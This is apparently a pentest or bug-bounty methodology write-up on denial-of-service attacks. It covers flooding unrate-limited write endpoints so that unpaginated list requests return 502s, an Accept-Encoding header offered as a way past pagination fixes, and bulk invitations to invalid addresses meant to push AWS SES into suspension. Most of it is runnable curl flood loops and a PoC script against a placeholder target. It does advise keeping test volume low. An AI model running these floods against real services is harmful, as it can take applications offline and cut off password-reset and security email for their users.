# DoS via Missing Rate Limits, Absent Pagination, and AWS SES Bounce Rate Abuse

## Overview

Apps exposing write endpoints without rate limits and read endpoints without pagination → resource exhaustion DoS: attacker pre-fills data store, then issues single read request forcing server to serialize unbounded response. Separate pattern: invitation/notification features without rate limiting + no input validation → bulk-sending to RFC 5322-invalid addresses drives AWS SES bounce rate above 10% suspension threshold, disabling all transactional email.

## Indicators of Vulnerability

- Write endpoint (group creation, record creation, invitation) accepts unlimited requests with no 429
- Read/list endpoint returns all records in single response body (no `page`, `limit`, `cursor` params)
- Server returns HTTP 502 or 504 when response payload exceeds threshold
- Invitation/notification endpoint accepts syntactically invalid email addresses (e.g., `user$1@anything.com`)
- Outbound email headers contain `X-SES-Message-ID` or `Message-ID` domain ending in `amazonses.com`
- No incremental back-off or concurrency cap on bulk-action endpoints

## Exploitation Methodology

### Part 1: Pagination-Absent DoS

1. **Identify write endpoint.** Create single resource, confirm 200/201, no rate limit.

2. **Flood data store.**

   ```bash
   for i in $(seq 1 5000); do
     curl -s -o /dev/null \
       -X POST https://target.example.com/api/v1/groups \
       -H "Cookie: session=<your_session_token>" \
       -H "Content-Type: application/json" \
       -d '{"name":"group'$i'"}' &
   done
   wait
   ```

3. **Trigger DoS.**

   ```bash
   curl -v https://target.example.com/api/v1/groups \
     -H "Cookie: session=<your_session_token>"
   # Expected: HTTP/1.1 502 Bad Gateway
   ```

4. **Test fix-bypass after pagination applied.** Two bypass vectors:

 A. **Grandfathered data:** Records created before cap may still exceed limit. Re-run GET without creating new records.

 B. **Malformed `Accept-Encoding` header:** Some reverse proxies mishandle non-standard directives:

      ```
      Accept-Encoding: gzip, gzip,deflate,br
      ```

 Doubled `gzip` outside RFC 7231 grammar; some middleware falls back to code path without pagination/size guard.

5. **Add concurrency.**

   ```bash
   for i in $(seq 1 10); do
     curl -s -o /dev/null \
       -w "%{http_code}\n" \
       https://target.example.com/api/v1/groups \
       -H "Cookie: session=<your_session_token>" \
       -H "Accept-Encoding: gzip, gzip,deflate,br" &
   done
   wait
   ```

### Part 2: AWS SES Bounce Rate Abuse

1. **Confirm AWS SES usage.** Send yourself invitation, inspect email headers:

   ```
   X-SES-Message-ID: <value>
   Message-ID: <id@us-east-1.amazonses.com>
   ```

2. **Confirm absent email validation.**

   ```
   POST /api/v1/invitations HTTP/1.1
   Host: target.example.com
   Content-Type: application/json
   Cookie: session=<your_session_token>

   {"email": "invalid$user1@nonexistent-domain-xyz.com"}
   ```

 If 200/201 → validation absent.

3. **Flood with RFC 5322-invalid addresses.** AWS SES receives hard bounce for each, incrementing bounce counter:

   ```bash
   for i in $(seq 1 200); do
     curl -s -o /dev/null \
       -X POST https://target.example.com/api/v1/invitations \
       -H "Cookie: session=<your_session_token>" \
       -H "Content-Type: application/json" \
       -d '{"email":"testbounce'$i'$invalid@no-such-domain-'$i'.example"}' &
   done
   wait
   ```

4. **Expected outcome.** Cumulative bounces push SES bounce rate above 10% → AWS suspends SES sending identity → all transactional email stops (password resets, alert notifications, security emails) until account owner contacts AWS support.

## Example Requests and Responses

### Unpaginated list request (DoS trigger)

```
GET /api/v1/groups HTTP/1.1
Host: target.example.com
Cookie: session=<your_session_token>
Accept-Encoding: gzip, gzip,deflate,br
```

```
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html><body><h1>502 Bad Gateway</h1></body></html>
```

### Invitation with invalid email address

```
POST /api/v1/invitations HTTP/1.1
Host: target.example.com
Content-Type: application/json
Cookie: session=<your_session_token>

{"email": "anyemail$1@anything.com"}   # $ not permitted in local-part per RFC 5322
```

**Vulnerable (absent validation):**

```
HTTP/1.1 201 Created
{"id": "inv_abc123", "status": "pending"}
```

**Not vulnerable:**

```
HTTP/1.1 422 Unprocessable Entity
{"error": "Invalid email address format"}
```

## Validation and Impact Demonstration

### CONFIRM

1. Create single record via write endpoint — confirm 200/201, no 429.
2. GET list endpoint — confirm all records returned in single body, no pagination tokens.
3. Submit RFC 5322-invalid address to invitation endpoint — confirm 200/201.
4. Inspect received email headers for `X-SES-Message-ID` or `amazonses.com` Message-ID domain.

### EXPLOIT

1. Create enough records for measurably large listing response (>50 MB or >10 seconds).
2. Issue GET, capture 502/504 or extreme latency.
3. For SES vector: send small controlled batch (20–50 invalid addresses), verify acceptance. Stop there — don't push to actual suspension.

### POC

```bash
# Step 1 — Confirm write with no rate limit
curl -i -X POST https://target.example.com/api/v1/groups \
  -H "Cookie: session=<session>" \
  -H "Content-Type: application/json" \
  -d '{"name":"poc-group-1"}'
# Expect: 201 Created

# Step 2 — Create records
for i in $(seq 2 500); do
  curl -s -o /dev/null \
    -X POST https://target.example.com/api/v1/groups \
    -H "Cookie: session=<session>" \
    -H "Content-Type: application/json" \
    -d '{"name":"poc-group-'$i'"}' &
done
wait

# Step 3 — Trigger DoS
curl -i https://target.example.com/api/v1/groups \
  -H "Cookie: session=<session>"
# Expect: 502 Bad Gateway or extreme latency

# Step 4 — Confirm SES acceptance of invalid address
curl -i -X POST https://target.example.com/api/v1/invitations \
  -H "Cookie: session=<session>" \
  -H "Content-Type: application/json" \
  -d '{"email":"poc$invalid1@no-mx-record.example"}'
# Expect: 201 Created
```

## Key Takeaways

- Pagination absence + unlimited writes = compound vulnerability: combination allows single authenticated request to crash server.
- Grandfathered-data bypass persists after patching: rate limits and record caps applied retroactively don't remove pre-existing data.
- Malformed `Accept-Encoding: gzip, gzip,deflate,br` can bypass server-side guards via inconsistent middleware handling.
- AWS SES bounce rate mechanics = cross-service DoS primitive: any app sending via SES without bulk-invite input validation can be forced into suspension (>10% bounce rate), disabling all transactional email.
- PoC discipline: demonstrate vulnerability with minimum volume — enough to show 502 or SES acceptance, not enough to suspend production email.
